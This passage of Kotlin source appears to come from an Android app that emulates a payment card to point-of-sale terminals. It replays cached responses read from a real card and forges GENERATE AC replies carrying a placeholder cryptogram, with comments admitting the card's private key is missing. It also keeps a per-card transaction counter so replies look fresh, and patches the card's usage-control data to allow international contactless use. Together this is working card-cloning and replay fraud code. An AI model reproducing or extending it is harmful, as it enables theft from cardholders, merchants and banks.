            Log.d(TAG, "🏦 ENHANCED DYNAMIC TRANSACTION AUTO-STARTED")
            Log.d(TAG, "🏦 ID: $transactionId")
            Log.d(TAG, "🏦 Amount: $amount $currencyName")
            Log.d(TAG, "🏦 Template Amount: $templateAmount")
            Log.d(TAG, "🏦 Currency: $currency")
            Log.d(TAG, "🏦 Merchant: $merchantName")
            Log.d(TAG, "🏦 Template Available: ${AMOUNT_TEMPLATES.containsKey(templateAmount)}")

            // Notify Flutter about dynamic amount detection with template info
            Handler(Looper.getMainLooper()).post {
                try {
                    methodChannel?.invokeMethod("onDynamicAmountDetected", mapOf(
                        "transactionId" to transactionId,
                        "amount" to amount,
                        "currency" to currency,
                        "currencyName" to currencyName,
                        "merchantName" to merchantName,
                        "templateAmount" to templateAmount,
                        "templateAvailable" to AMOUNT_TEMPLATES.containsKey(templateAmount),
                        "autoDetected" to true,
                        "detectionType" to "enhanced_template",
                        "timestamp" to System.currentTimeMillis()
                    ))
                } catch (e: Exception) {
                    Log.e(TAG, "Error notifying Flutter: $e")
                }
            }
        }

        fun startTransaction(transactionId: String, amount: String, merchant: String) {
            currentTransactionId = transactionId
            transactionAmount = amount
            merchantName = merchant
            isTransactionMode = true
            transactionStartTime = System.currentTimeMillis()
            transactionCommands.clear()

            // Set expected flow based on card type
            expectedTransactionFlow = when (detectedCardType) {
                "VISA" -> mutableListOf("PPSE", "AID", "GPO", "READ_RECORD", "GENERATE_AC")
                "MASTERCARD" -> mutableListOf("PPSE", "AID", "GPO", "READ_RECORD", "GENERATE_AC")
                "RUPAY" -> mutableListOf("PPSE", "AID", "GPO", "READ_RECORD")
                else -> mutableListOf("PPSE", "AID", "GPO", "READ_RECORD")
            }

            Log.d(TAG, "🏦 TRANSACTION STARTED")
            Log.d(TAG, "🏦 ID: $transactionId")
            Log.d(TAG, "🏦 Amount: $amount")
            Log.d(TAG, "🏦 Merchant: $merchant")
            Log.d(TAG, "🏦 Card Type: $detectedCardType")
            Log.d(TAG, "🏦 Expected Flow: ${expectedTransactionFlow.joinToString(" → ")}")

            // Notify Flutter about transaction start
            Handler(Looper.getMainLooper()).post {
                try {
                    methodChannel?.invokeMethod("onTransactionStarted", mapOf(
                        "transactionId" to transactionId,
                        "amount" to amount,
                        "merchant" to merchant,
                        "cardType" to detectedCardType,
                        "timestamp" to System.currentTimeMillis()
                    ))
                } catch (e: Exception) {
                    Log.e(TAG, "Error notifying Flutter about transaction start: $e")
                }
            }
        }

        fun endTransaction(status: String, reason: String = "") {
            if (!isTransactionMode) return

            val duration = System.currentTimeMillis() - transactionStartTime
            val commandCount = transactionCommands.size

            Log.d(TAG, "🏦 TRANSACTION ENDED")
            Log.d(TAG, "🏦 Status: $status")
            Log.d(TAG, "🏦 Duration: ${duration}ms")
            Log.d(TAG, "🏦 Commands: $commandCount")
            Log.d(TAG, "🏦 Reason: $reason")

            // Notify Flutter about transaction end
            Handler(Looper.getMainLooper()).post {
                try {
                    methodChannel?.invokeMethod("onTransactionCompleted", mapOf(
                        "transactionId" to currentTransactionId,
                        "status" to status,
                        "duration" to duration,
                        "commandCount" to commandCount,
                        "commands" to transactionCommands.toList(),
                        "reason" to reason,
                        "timestamp" to System.currentTimeMillis()
                    ))
                } catch (e: Exception) {
                    Log.e(TAG, "Error notifying Flutter about transaction end: $e")
                }
            }

            // Reset transaction state
            currentTransactionId = null
            transactionAmount = null
            merchantName = null
            isTransactionMode = false
            transactionCommands.clear()
            expectedTransactionFlow.clear()
        }

        private fun logTransactionCommand(command: String, response: String, processingTime: Long) {
            if (!isTransactionMode) return

            val commandType = getCommandType(command)
            val commandData = mapOf(
                "command" to command,
                "response" to response,
                "type" to commandType,
                "timestamp" to System.currentTimeMillis(),
                "processingTime" to processingTime,
                "sequence" to (transactionCommands.size + 1)
            )

            transactionCommands.add(commandData)

            Log.d(TAG, "🏦 CMD #${transactionCommands.size}: $commandType")
            Log.d(TAG, "🏦 Processing: ${processingTime}ms")

            // Check if this completes expected flow
            checkTransactionProgress(commandType)
        }

        private fun checkTransactionProgress(commandType: String) {
            val progressMap = mapOf(
                "PPSE" to "PPSE",
                "AID" to "AID",
                "GPO" to "GPO",
                "READ_RECORD" to "READ_RECORD",
                "GENERATE_AC" to "GENERATE_AC"
            )

            val flowStep = progressMap[commandType]
            if (flowStep != null && expectedTransactionFlow.contains(flowStep)) {
                expectedTransactionFlow.remove(flowStep)

                Log.d(TAG, "🏦 PROGRESS: $flowStep completed")
                Log.d(TAG, "🏦 Remaining: ${expectedTransactionFlow.joinToString(", ")}")

                // Notify Flutter about progress
                Handler(Looper.getMainLooper()).post {
                    try {
                        methodChannel?.invokeMethod("onTransactionProgress", mapOf(
                            "transactionId" to currentTransactionId,
                            "completedStep" to flowStep,
                            "remainingSteps" to expectedTransactionFlow.toList(),
                            "progress" to ((transactionCommands.size.toFloat() / (transactionCommands.size + expectedTransactionFlow.size)) * 100).toInt()
                        ))
                    } catch (e: Exception) {
                        Log.e(TAG, "Error notifying Flutter about progress: $e")
                    }
                }

                // Check if transaction is complete
                if (expectedTransactionFlow.isEmpty()) {
                    Log.d(TAG, "🏦 TRANSACTION FLOW COMPLETED!")
                    endTransaction("COMPLETED", "All expected commands processed")
                }
            }
        }

        private fun startAntiDeactivationHeartbeat() {
            stopAntiDeactivationHeartbeat() // Stop any existing timer

            antiDeactivationTimer = Timer("AntiDeactivationHeartbeat", true)
            antiDeactivationTimer?.scheduleAtFixedRate(object : TimerTask() {
                override fun run() {
                    if (forceStayActive) {
                        Log.d(TAG, "💓 Anti-deactivation heartbeat - Keeping RuPay HCE alive")
                        // Update timestamp to show activity
                        lastCommandTime = System.currentTimeMillis()
                    }
                }
            }, 1000L, 2000L) // Every 2 seconds

            Log.d(TAG, "💓 Anti-deactivation heartbeat started for RuPay")
        }

        private fun stopAntiDeactivationHeartbeat() {
            antiDeactivationTimer?.cancel()
            antiDeactivationTimer = null
            Log.d(TAG, "💓 Anti-deactivation heartbeat stopped")
        }

        private fun generateGpoFallbackResponse(): String {
            return when (detectedCardType) {
                "RUPAY" -> {
                    val rupayFallback = "8012" +
                            "94105000000000000000000000000000" +
                            "9000"
                    Log.d(TAG, "🔄 Generated RuPay GPO fallback: $rupayFallback")
                    rupayFallback
                }
                "VISA" -> {
                    val visaFallback = "8012" +
                            "94104000000000000000000000000000" +
                            "9000"
                    Log.d(TAG, "🔄 Generated Visa GPO fallback: $visaFallback")
                    visaFallback
                }
                else -> {
                    "8012" + "94105000000000000000000000000000" + "9000"
                }
            }
        }

        private fun getReadRecordCommand(key: String): String? {
            return when (key) {
                "READ_RECORD_1_SFI1" -> "00B2010C00"
                "READ_RECORD_2_SFI1" -> "00B2020C00"
                "READ_RECORD_3_SFI1" -> "00B2030C00"
                "READ_RECORD_4_SFI1" -> "00B2040C00"
                "READ_RECORD_5_SFI1" -> "00B2050C00"
                "READ_RECORD_6_SFI1" -> "00B2060C00"
                "READ_RECORD_7_SFI1" -> "00B2070C00"
                "READ_RECORD_8_SFI1" -> "00B2080C00"
                "READ_RECORD_9_SFI1" -> "00B2090C00"
                "READ_RECORD_10_SFI1" -> "00B20A0C00"
                "READ_RECORD_11_SFI1" -> "00B20B0C00"
                "READ_RECORD_12_SFI1" -> "00B20C0C00"

                "READ_RECORD_1" -> "00B2011400"
                "READ_RECORD_2" -> "00B2021400"
                "READ_RECORD_3" -> "00B2031400"
                "READ_RECORD_4" -> "00B2041400"
                "READ_RECORD_5_SFI2" -> "00B2051400"
                "READ_RECORD_6_SFI2" -> "00B2061400"
                "READ_RECORD_7_SFI2" -> "00B2071400"
                "READ_RECORD_8_SFI2" -> "00B2081400"
                "READ_RECORD_9_SFI2" -> "00B2091400"
                "READ_RECORD_10_SFI2" -> "00B20A1400"

                "READ_RECORD_1_SFI3" -> "00B2011C00"
                "READ_RECORD_2_SFI3" -> "00B2021C00"
                "READ_RECORD_3_SFI3" -> "00B2031C00"
                "READ_RECORD_4_SFI3" -> "00B2041C00"
                "READ_RECORD_5_SFI3" -> "00B2051C00"
                "READ_RECORD_6_SFI3" -> "00B2061C00"
                "READ_RECORD_7_SFI3" -> "00B2071C00"
                "READ_RECORD_8_SFI3" -> "00B2081C00"
                "READ_RECORD_9_SFI3" -> "00B2091C00"
                "READ_RECORD_10_SFI3" -> "00B20A1C00"

                "READ_RECORD_1_SFI4" -> "00B2012400"
                "READ_RECORD_2_SFI4" -> "00B2022400"
                "READ_RECORD_3_SFI4" -> "00B2032400"
                "READ_RECORD_4_SFI4" -> "00B2042400"
                "READ_RECORD_5_SFI4" -> "00B2052400"
                "READ_RECORD_6_SFI4" -> "00B2062400"
                "READ_RECORD_7_SFI4" -> "00B2072400"
                "READ_RECORD_8_SFI4" -> "00B2082400"
                "READ_RECORD_9_SFI4" -> "00B2092400"
                "READ_RECORD_10_SFI4" -> "00B20A2400"

                "READ_RECORD_1_SFI5" -> "00B2012C00"
                "READ_RECORD_2_SFI5" -> "00B2022C00"
                "READ_RECORD_3_SFI5" -> "00B2032C00"
                "READ_RECORD_4_SFI5" -> "00B2042C00"
                "READ_RECORD_5_SFI5" -> "00B2052C00"
                "READ_RECORD_6_SFI5" -> "00B2062C00"
                "READ_RECORD_7_SFI5" -> "00B2072C00"
                "READ_RECORD_8_SFI5" -> "00B2082C00"

                "READ_RECORD_1_SFI6" -> "00B2013400"
                "READ_RECORD_2_SFI6" -> "00B2023400"
                "READ_RECORD_3_SFI6" -> "00B2033400"
                "READ_RECORD_4_SFI6" -> "00B2043400"
                "READ_RECORD_5_SFI6" -> "00B2053400"
                "READ_RECORD_6_SFI6" -> "00B2063400"
                "READ_RECORD_7_SFI6" -> "00B2073400"
                "READ_RECORD_8_SFI6" -> "00B2083400"

                "READ_RECORD_1_SFI7" -> "00B2013C00"
                "READ_RECORD_2_SFI7" -> "00B2023C00"
                "READ_RECORD_3_SFI7" -> "00B2033C00"
                "READ_RECORD_4_SFI7" -> "00B2043C00"
                "READ_RECORD_5_SFI7" -> "00B2053C00"
                "READ_RECORD_6_SFI7" -> "00B2063C00"
                "READ_RECORD_7_SFI7" -> "00B2073C00"
                "READ_RECORD_8_SFI7" -> "00B2083C00"

                "READ_RECORD_1_SFI8" -> "00B2014400"
                "READ_RECORD_2_SFI8" -> "00B2024400"
                "READ_RECORD_3_SFI8" -> "00B2034400"
                "READ_RECORD_4_SFI8" -> "00B2044400"

                "READ_RECORD_1_SFI9" -> "00B2014C00"
                "READ_RECORD_2_SFI9" -> "00B2024C00"

                "READ_RECORD_1_SFI10" -> "00B2015400"
                "READ_RECORD_2_SFI10" -> "00B2025400"
                else -> null
            }
        }

        fun resetTransactionState() {
            transactionActive = false
            ppseResponded = false
            aidResponded = false
            gpoResponded = false
            lastCommandTime = 0L
            commandSequence = 0
            lastCommand = ""
            duplicateCommandCount = 0

            // Only reset protection for Visa cards
            if (detectedCardType != "RUPAY") {
                preventDeactivation = false
                forceStayActive = false
                stopAntiDeactivationHeartbeat()
            }

            Log.d(TAG, "🔄 Transaction state reset")
        }

        private fun shouldPreventDeactivation(): Boolean {
            // NUCLEAR OPTION: Always prevent for RuPay cards
            if (forceStayActive) {
                Log.d(TAG, "🔒 NUCLEAR PROTECTION - RuPay card MUST stay active")
                return true
            }

            // Standard protection for any prevented cards
            if (preventDeactivation) {
                Log.d(TAG, "🔒 STANDARD PROTECTION - Deactivation blocked")
                return true
            }

            // For Visa cards, prevent deactivation if transaction is in progress
            if (ppseResponded && !isTransactionComplete()) {
                Log.d(TAG, "🔄 TRANSACTION PROTECTION - Visa transaction in progress")
                return true
            }

            val currentTime = System.currentTimeMillis()
            if (transactionActive && (currentTime - lastCommandTime) < TRANSACTION_TIMEOUT) {
                Log.d(TAG, "🔄 TIMEOUT PROTECTION - Transaction timeout not reached")
                return true
            }

            return false
        }

        private fun isTransactionComplete(): Boolean {
            return ppseResponded && aidResponded && gpoResponded
        }

        private fun updateCommandSequence(hexCommand: String) {
            if (hexCommand == lastCommand) {
                duplicateCommandCount++
                Log.d(TAG, "⚠️ DUPLICATE COMMAND detected: $hexCommand (count: $duplicateCommandCount)")
            } else {
                commandSequence++
                lastCommand = hexCommand
                duplicateCommandCount = 0
                Log.d(TAG, "🔄 NEW COMMAND in sequence: $commandSequence")
            }
        }

        private fun shouldAcceptAID(aidCommand: String): Boolean {
            if (detectedCardType == null) {
                Log.w(TAG, "⚠️ No card type detected, accepting all AIDs")
                return true
            }

            val extractedAID = extractAIDFromCommand(aidCommand)
            if (extractedAID == null) {
                Log.w(TAG, "⚠️ Could not extract AID from command: $aidCommand")
                return false
            }

            Log.d(TAG, "🔍 Checking AID: $extractedAID for card type: $detectedCardType")

            // PHASE 3E: Reject UnionPay regardless of detected card type — QPBOC requires
            // an ICC private key we don't have; fast rejection prevents terminal hang.
            if (UNIONPAY_AID_PATTERNS.any { extractedAID.startsWith(it) }) {
                Log.w(TAG, "⚠️ PHASE 3E: UnionPay AID rejected (QPBOC out of scope): $extractedAID")
                return false
            }

            return when (detectedCardType) {
                "RUPAY" -> {
                    val isRupayAID = RUPAY_AID_PATTERNS.any { extractedAID.startsWith(it) }
                    Log.d(TAG, "🏦 RuPay AID check: $isRupayAID")
                    isRupayAID
                }
                "MASTERCARD" -> {
                    val isMasterCardAID = MASTERCARD_AID_PATTERNS.any { extractedAID.startsWith(it) }
                    Log.d(TAG, "🏦 MasterCard AID check: $isMasterCardAID")
                    isMasterCardAID
                }
                "VISA" -> {
                    val isVisaAID = VISA_AID_PATTERNS.any { extractedAID.startsWith(it) }
                    Log.d(TAG, "🏦 Visa AID check: $isVisaAID")
                    isVisaAID
                }
                "VERVE" -> {
                    // PHASE 3D: Verve — Nigerian local network (AID A0000003710001)
                    val isVerveAID = VERVE_AID_PATTERNS.any { extractedAID.startsWith(it) }
                    Log.d(TAG, "🏦 Verve AID check: $isVerveAID")
                    isVerveAID
                }
                else -> {
                    Log.w(TAG, "⚠️ Unknown card type: $detectedCardType")
                    false
                }
            }
        }

        private fun extractAIDFromCommand(command: String): String? {
            return try {
                if (!command.startsWith("00A40400")) return null
                if (command.length < 12) return null

                val lengthHex = command.substring(8, 10)
                val length = lengthHex.toInt(16)

                if (length <= 0 || length > 16) return null

                val aidStart = 10
                val aidEnd = aidStart + (length * 2)

                if (aidEnd > command.length) return null

                command.substring(aidStart, aidEnd)
            } catch (e: Exception) {
                Log.e(TAG, "Error extracting AID: $e")
                null
            }
        }

        private fun getCardTypeFromAID(aid: String): String {
            return when {
                VISA_AID_PATTERNS.any { aid.startsWith(it) } -> "Visa"
                MASTERCARD_AID_PATTERNS.any { aid.startsWith(it) } -> "MasterCard"
                RUPAY_AID_PATTERNS.any { aid.startsWith(it) } -> "RuPay"
                VERVE_AID_PATTERNS.any { aid.startsWith(it) } -> "Verve"       // PHASE 3D
                UNIONPAY_AID_PATTERNS.any { aid.startsWith(it) } -> "UnionPay" // PHASE 3E
                else -> "Unknown"
            }
        }

        private fun getCommandType(hexCommand: String): String {
            return when {
                hexCommand.startsWith("00A404") && hexCommand.contains("325041592E5359532E444446303100") -> "PPSE"
                hexCommand.startsWith("00A40400") -> "AID"
                hexCommand.startsWith("80A8") -> "GPO"
                hexCommand.startsWith("00B2") -> "READ_RECORD"
                else -> "UNKNOWN"
            }
        }

        private fun formatDetectedAmount(amountInCents: Long): String {
            val dollars = amountInCents / 100.0
            return String.format("%.2f", dollars)
        }

        fun enableUniversalConnectionStability() {
            connectionStabilityMode = true
            commandSequenceActive = true
            transactionInProgress = true
            lastCommandTime = System.currentTimeMillis()

            startConnectionStabilityHeartbeat()

            Log.d(TAG, "🌐 UNIVERSAL CONNECTION STABILITY ENABLED")
            Log.d(TAG, "🌐 All card types protected from premature deactivation")
        }

        private fun startConnectionStabilityHeartbeat() {
            stopConnectionStabilityHeartbeat() // Stop any existing timer

            stabilityTimer = Timer("UniversalConnectionStability", true)
            stabilityTimer?.scheduleAtFixedRate(object : TimerTask() {
                override fun run() {
                    if (connectionStabilityMode && transactionInProgress) {
                        val currentTime = System.currentTimeMillis()
                        val timeSinceLastCommand = currentTime - lastCommandTime

                        if (timeSinceLastCommand < CONNECTION_TIMEOUT) {
                            Log.d(TAG, "💓 Connection stability heartbeat - keeping HCE alive")
                            // Update activity timestamp
                            lastCommandTime = currentTime
                        } else {
                            Log.d(TAG, "🌐 Connection timeout reached, allowing natural deactivation")
                            disableConnectionStability()
                        }
                    }
                }
            }, HEARTBEAT_INTERVAL, HEARTBEAT_INTERVAL)

            Log.d(TAG, "💓 Universal connection stability heartbeat started")
        }

        // NEW: Stop connection stability heartbeat
        private fun stopConnectionStabilityHeartbeat() {
            stabilityTimer?.cancel()
            stabilityTimer = null
            Log.d(TAG, "💓 Connection stability heartbeat stopped")
        }

        // NEW: Disable connection stability
        private fun disableConnectionStability() {
            connectionStabilityMode = false
            commandSequenceActive = false
            transactionInProgress = false
            stopConnectionStabilityHeartbeat()
            Log.d(TAG, "🌐 Universal connection stability disabled")
        }

        private fun checkTransactionCompletion() {
            // VISA and MASTERCARD require GENERATE_AC before completing — do not
            // prematurely kill connection stability for these card types.
            if (detectedCardType == "VISA" || detectedCardType == "MASTERCARD") return

            // For other card types (RUPAY, unknown), allow early completion detection
            if (ppseResponded && aidResponded && gpoResponded) {
                val commandsSinceGPO = commandSequence - 3 // Approximate

                if (commandsSinceGPO >= 3) {
                    Log.d(TAG, "🎯 Transaction appears complete - allowing natural deactivation")
                    disableConnectionStability()
                }
            }
        }

        // ── PHASE 2: static helpers (companion-accessible) ─────────────────

        /**
         * Build a TC (offline approved) GENERATE AC response.
         * PHASE 5B: Includes IAD (9F10) from real card if available, so the POS carries
         * proper issuer context for batch clearing.
         */
        fun buildTCResponse(): String {
            val atcHex = storedATC.toString(16).uppercase().padStart(4, '0')
            return buildACResponse(cid = "40", atcHex = atcHex)
        }

        /**
         * Build an ARQC (online authorization request) GENERATE AC response.
         * PHASE 5B: Includes IAD (9F10) from real card if available.
         */
        fun buildARQCResponse(): String {
            val atcHex = storedATC.toString(16).uppercase().padStart(4, '0')
            return buildACResponse(cid = "80", atcHex = atcHex)
        }

        /**
         * PHASE 5B: Shared AC response builder.
         * Always includes 9F27 (CID), 9F36 (ATC), 9F26 (AC).
         * Appends 9F10 (IAD) when storedIAD is available.
         */
        private fun buildACResponse(cid: String, atcHex: String): String {
            val base = "9F2701${cid}9F3602${atcHex}9F26080000000000000001"
            val iad = storedIAD
            val body = if (iad != null) {
                val iadLenHex = (iad.length / 2).toString(16).uppercase().padStart(2, '0')
                "${base}9F10${iadLenHex}${iad}"
            } else {
                base
            }
            val outerLen = (body.length / 2).toString(16).uppercase().padStart(2, '0')
            return "77${outerLen}${body}9000"
        }

        /**
         * Generic TLV parser: finds the first occurrence of [tag] in [hex] and returns its value.
         * Supports 1–4 char tags and multi-byte (0x81/0x82) length fields.
         */
        fun extractTagValueFromHex(hex: String, tag: String): String? {
            val upper = hex.uppercase()
            val tagUpper = tag.uppercase()
            val tagIdx = upper.indexOf(tagUpper)
            if (tagIdx == -1) return null
            val lenStart = tagIdx + tagUpper.length
            if (lenStart + 2 > upper.length) return null
            val firstLen = upper.substring(lenStart, lenStart + 2).toIntOrNull(16) ?: return null
            val (lenFieldHexLen, valueLen) = when (firstLen) {
                0x81 -> {
                    if (lenStart + 4 > upper.length) return null
                    Pair(4, upper.substring(lenStart + 2, lenStart + 4).toIntOrNull(16) ?: return null)
                }
                0x82 -> {
                    if (lenStart + 6 > upper.length) return null
                    Pair(6, upper.substring(lenStart + 2, lenStart + 6).toIntOrNull(16) ?: return null)
                }
                else -> Pair(2, firstLen)
            }
            val valueStart = lenStart + lenFieldHexLen
            val valueEnd = valueStart + valueLen * 2
            if (valueEnd > upper.length) return null
            return upper.substring(valueStart, valueEnd)
        }

        /**
         * Extract PAN from Track 2 Equivalent Data (tag 57).
         * Format: PAN D expiry service_code ... — PAN is everything before 'D'.
         */
        fun extractPANFromTrack2(track2Hex: String): String? {
            val upper = track2Hex.uppercase()
            val sepIdx = upper.indexOf('D')
            if (sepIdx < 8) return null
            return upper.substring(0, sepIdx)
        }

        fun loadATCFromPrefs(pan: String): Int {
            return try {
                appContext?.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
                    ?.getInt("atc_$pan", 1) ?: 1
            } catch (e: Exception) {
                Log.w(TAG, "⚠️ PHASE 2: Failed to load ATC from prefs: ${e.message}")
                1
            }
        }

        fun saveATCToPrefs(pan: String, atc: Int) {
            try {
                appContext?.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
                    ?.edit()?.putInt("atc_$pan", atc)?.apply()
            } catch (e: Exception) {
                Log.w(TAG, "⚠️ PHASE 2: Failed to save ATC to prefs: ${e.message}")
            }
        }

        // ── END PHASE 2 static helpers ──────────────────────────────────────

        // PHASE 3B: Scan cached READ_RECORD responses for CVM List (tag 8E) and log presence.
        // Called from updateResponseCache() after all records are loaded.
        private fun scanAndValidateCVMList() {
            val readRecordKeys = responseCache.keys.filter { it.startsWith("00B2") }
            if (readRecordKeys.isEmpty()) {
                Log.w(TAG, "⚠️ PHASE 3B: No READ_RECORD responses in cache — cannot check CVM list")
                return
            }
            for (key in readRecordKeys) {
                val response = responseCache[key] ?: continue
                val cvm = extractTagValueFromHex(response, "8E")
                if (cvm != null) {
                    Log.d(TAG, "✅ PHASE 3B: CVM List (8E) found in $key — ${cvm.take(32)}${if (cvm.length > 32) "..." else ""}")
                    return
                }
            }
            Log.w(TAG, "⚠️ PHASE 3B: CVM List (8E) not found in any READ_RECORD — terminal may default to signature or no-CVM")
        }

        // PHASE 3F: Extract transaction amount (in minor units) from GPO PDOL data.
        // Assumes common VISA/MC PDOL layout: TTQ(4B) + Amount(6B) + ...
        // Returns 0 if parsing fails or amount is absent.
        private fun extractAmountMinorFromGPO(gpoCommand: String): Long {
            return try {
                // GPO format: 80A80000[Lc]83[len][PDOL data]
                // Header bytes: CLA(1)+INS(1)+P1(1)+P2(1)+Lc(1)+83(1)+len(1) = 7 bytes = 14 hex chars
                if (gpoCommand.length < 28) return 0L
                val pdolStart = 14
                val amountStart = pdolStart + 8  // skip TTQ (4 bytes = 8 hex)
                if (gpoCommand.length < amountStart + 12) return 0L
                val amountHex = gpoCommand.substring(amountStart, amountStart + 12)
                amountHex.toLongOrNull() ?: 0L
            } catch (e: Exception) {
                0L
            }
        }

        /**
         * PHASE 5.1: Set international contactless bit (0x40) in AUC (tag 9F07) byte 2.
         *
         * Some cards have byte2=0x80 (domestic contactless only). When the POS terminal
         * country differs from the card country, the international AUC check fails and
         * the terminal aborts contactless without GENERATE AC (Scenario B).
         * Setting bit 0x40 (international contactless allowed) ensures the check passes.
         */
        fun enableInternationalContactless(recordHex: String): String {
            val upper = recordHex.uppercase()
            val aucRegex = Regex("9F0702([0-9A-F]{2})([0-9A-F]{2})")
            return aucRegex.replace(upper) { mr ->
                val byte1 = mr.groupValues[1]
                val byte2 = mr.groupValues[2].toInt(16)
                if ((byte2 and 0x40) != 0) {
                    mr.value // already set
                } else {
                    val newByte2 = (byte2 or 0x40).toString(16).uppercase().padStart(2, '0')
                    Log.d(TAG, "🔧 READ_RECORD: AUC (9F07) byte2 0x${mr.groupValues[2]} → 0x$newByte2 (international contactless enabled)")
                    "9F0702${byte1}${newByte2}"
                }
            }
        }
    }

    override fun processCommandApdu(commandApdu: ByteArray?, extras: Bundle?): ByteArray {
        val startTime = System.currentTimeMillis()
        lastCommandTime = startTime

        // PHASE 2: Lazy-init application context for SharedPreferences (service IS a Context)
        if (appContext == null) appContext = applicationContext

        commandApdu?.let { apdu ->
            val hexCommand = bytesToHex(apdu)
            val processingStartTime = System.currentTimeMillis()

            // PHASE 3G Change 9: Log session start with card type and ATC for diagnostics
            if (commandSequence == 0) {
                Log.d(TAG, "🏷️ PHASE 3G: Session start — cardType=${detectedCardType ?: "NONE"}, ATC=$storedATC, PAN=${storedPAN?.take(8) ?: "none"}")
            }

            // Enable connection stability on first command
            if (!connectionStabilityMode && commandSequence == 0) {
                enableUniversalConnectionStability()
            }

            // Update connection activity
            if (connectionStabilityMode) {
                lastCommandTime = System.currentTimeMillis()
                Log.d(TAG, "🌐 Command activity recorded - connection kept alive")
            }

            Log.d(TAG, "📥 $hexCommand")

            // Dynamic amount detection
            if (dynamicTransactionMode && hexCommand.startsWith("80A8")) {
                Log.d(TAG, "🔍 DYNAMIC AMOUNT DETECTION WITH STABILITY")
                val detectedAmountHex = processGPOWithFixedAmountDetection(hexCommand)
                if (detectedAmountHex != null) {
                    Log.d(TAG, "✅ Amount detection successful with stable connection!")
                }
            }

            if (isTransactionMode) {
                Log.d(TAG, "🏦 TXN[${currentTransactionId}] Processing with stability...")
            }

            updateCommandSequence(hexCommand)
            transactionActive = true

            // --- Helper to notify Flutter of every APDU exchange ---
            fun notifyApduExchange(responseHex: String, description: String, matched: Boolean) {
                val processingTime = System.currentTimeMillis() - processingStartTime

                // Extract SW1SW2 (last 4 hex chars = 2 bytes) from response
                val sw1sw2 = if (responseHex.length >= 4) responseHex.substring(responseHex.length - 4) else responseHex
                val swDescription = when (sw1sw2.uppercase()) {
                    "9000" -> "SUCCESS"
                    "6A82" -> "FILE_NOT_FOUND"
                    "6A81" -> "FUNCTION_NOT_SUPPORTED"
                    "6A86" -> "INCORRECT_P1P2"
                    "6A88" -> "REFERENCED_DATA_NOT_FOUND"
                    "6D00" -> "INS_NOT_SUPPORTED"
                    "6E00" -> "CLA_NOT_SUPPORTED"
                    "6700" -> "WRONG_LENGTH"
                    "6985" -> "CONDITIONS_NOT_SATISFIED"
                    "6984" -> "REFERENCED_DATA_INVALIDATED"
                    "6283" -> "SELECTED_FILE_INVALIDATED"
                    else -> "SW=$sw1sw2"
                }

                // Classify command type
                val commandType = classifyCommand(hexCommand)

                Handler(Looper.getMainLooper()).post {
                    try {
                        methodChannel?.invokeMethod("onPosApduExchange", mapOf(
                            "commandHex" to hexCommand,
                            "responseHex" to responseHex,
                            "description" to description,
                            "commandType" to commandType,
                            "matched" to matched,
                            "sequence" to commandSequence,
                            "processingTimeMs" to processingTime,
                            "cardType" to (detectedCardType ?: "UNKNOWN"),
                            "sw1sw2" to sw1sw2,
                            "swDescription" to swDescription,
                            "commandLength" to hexCommand.length / 2,
                            "responseLength" to responseHex.length / 2,
                            "timestamp" to System.currentTimeMillis()
                        ))
                    } catch (e: Exception) {
                        Log.e(TAG, "Error notifying APDU exchange: $e")
                    }
                }
            }

            // SPEED OPTIMIZATION: Check cache FIRST
            val cachedResponse = responseCache[hexCommand]
            if (cachedResponse != null) {
                updateTransactionState(hexCommand)
                val processingTime = System.currentTimeMillis() - processingStartTime

                if (connectionStabilityMode) {
                    checkTransactionCompletion()
                }

                if (isTransactionMode) {
                    logTransactionCommand(hexCommand, cachedResponse, processingTime)
                }

                notifyApduExchange(cachedResponse, classifyCommand(hexCommand), true)
                Log.d(TAG, "📤 Direct: ${cachedResponse.substring(0, minOf(10, cachedResponse.length))}... (${processingTime}ms)")
                return hexToBytes(cachedResponse)
            }


            // UNIVERSAL GENERATE AC handler — covers ALL card types (Phase 3G + Pre-Phase 0)
            if (hexCommand.startsWith("80AE")) {
                // PHASE 2: ATC exhaustion guard — block if counter is maxed
                if (storedATC >= ATC_MAX) {
                    Log.e(TAG, "❌ PHASE 2: ATC exhausted (0xFFFF) — re-read physical card required")
                    notifyApduExchange("6A82", "GENERATE_AC_ATC_EXHAUSTED", false)
                    return hexToBytes("6A82")
                }

                // PRE-PHASE 0: Scenario A confirmed — 80AE received from POS terminal
                if (!pre0GenerateACReceived) {
                    pre0GenerateACReceived = true
                    Log.d(TAG, "")
                    Log.d(TAG, "╔══════════════════════════════════════════════════╗")
                    Log.d(TAG, "║  PRE-PHASE-0: ✅ SCENARIO A CONFIRMED           ║")
                    Log.d(TAG, "║  80AE GENERATE AC received from POS terminal    ║")
                    Log.d(TAG, "║  HCE-side fix is the correct path forward       ║")
                    Log.d(TAG, "╚══════════════════════════════════════════════════╝")
                    Log.d(TAG, "")
                }
                pre0SessionCommandTypes.add("GENERATE_AC")

                Log.d(TAG, "📋 PHASE 2: Serving GENERATE AC with ATC=$storedATC (TTQ=$storedTTQ)")
                val result = when (detectedCardType) {
                    "MASTERCARD" -> handleGenerateACPatternEnhanced(hexCommand, startTime)
                    "VISA"       -> handleVisaGenerateAC(hexCommand, startTime)
                    "RUPAY"      -> {
                        Log.d(TAG, "ℹ️ RuPay: GENERATE AC not expected in domestic flow — returning 6A82")
                        hexToBytes("6A82")
                    }
                    else         -> {
                        // Verve, Amex, JCB, Maestro, Discover, unknown — universal TC fallback
                        Log.d(TAG, "🌐 Universal GENERATE AC handler for card type: $detectedCardType")
                        handleGenerateACPatternEnhanced(hexCommand, startTime)
                    }
                }

                // PHASE 2: Increment ATC after every GENERATE AC served (prevents replay)
                storedATC = (storedATC + 1).coerceAtMost(ATC_MAX)
                storedPAN?.let { pan -> saveATCToPrefs(pan, storedATC) }
                Log.d(TAG, "📋 PHASE 2: ATC incremented → now $storedATC (saved to prefs)")

                if (isTransactionMode) {
                    logTransactionCommand(hexCommand, bytesToHex(result), System.currentTimeMillis() - startTime)
                }
                notifyApduExchange(bytesToHex(result), "GENERATE_AC", true)
                return result
            }

            // Handle AID commands with filtering (only if not cached)
            if (isAIDCommand(hexCommand)) {
                val result = handleAIDCommand(hexCommand, startTime)
                notifyApduExchange(bytesToHex(result), "SELECT_AID", true)
                return result
            }

            // Enhanced GPO handling with fallback support
            if (isGPOCommand(hexCommand)) {
                val result = handleGPOCommand(hexCommand, startTime)
                notifyApduExchange(bytesToHex(result), "GPO", true)
                return result
            }

            // READ_RECORD pattern matching
            if (hexCommand.startsWith("00B2")) {
